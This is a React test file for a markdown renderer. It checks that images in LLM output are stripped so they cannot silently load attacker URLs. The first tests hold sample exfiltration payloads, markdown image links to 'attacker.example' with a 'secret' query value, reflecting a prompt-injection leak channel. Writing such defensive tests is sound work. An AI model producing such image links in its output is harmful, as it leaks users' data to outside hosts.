import { render } from "@testing-library/react";
import { describe, expect, it } from "vitest";

import { MarkdownContent } from "@/components/MarkdownContent";

describe("MarkdownContent (F3a: no auto-loading images from LLM output)", () => {
  it("does not render images from markdown", () => {
    const { container } = render(
      <MarkdownContent content={"Summary ![x](https://attacker.example/p.png?d=secret) end"} />
    );
    expect(container.querySelector("img")).toBeNull();
    expect(container.innerHTML).not.toContain("attacker.example");
  });

  it("does not render reference-style or linked images", () => {
    const { container } = render(
      <MarkdownContent
        content={"[![badge](https://attacker.example/b.png)](https://example.com)\n\n![ref][1]\n\n[1]: https://attacker.example/r.png"}
      />
    );
    expect(container.querySelector("img")).toBeNull();
  });

  it("still renders links, bold and tables", () => {
    const { container } = render(
      <MarkdownContent
        content={"**Bold** and [docs](https://example.com)\n\n| A | B |\n| - | - |\n| 1 | 2 |"}
      />
    );
    expect(container.querySelector("strong")?.textContent).toBe("Bold");
    const link = container.querySelector("a");
    expect(link?.getAttribute("href")).toBe("https://example.com");
    expect(link?.getAttribute("rel")).toBe("noopener noreferrer");
    expect(container.querySelector("table")).not.toBeNull();
  });
});
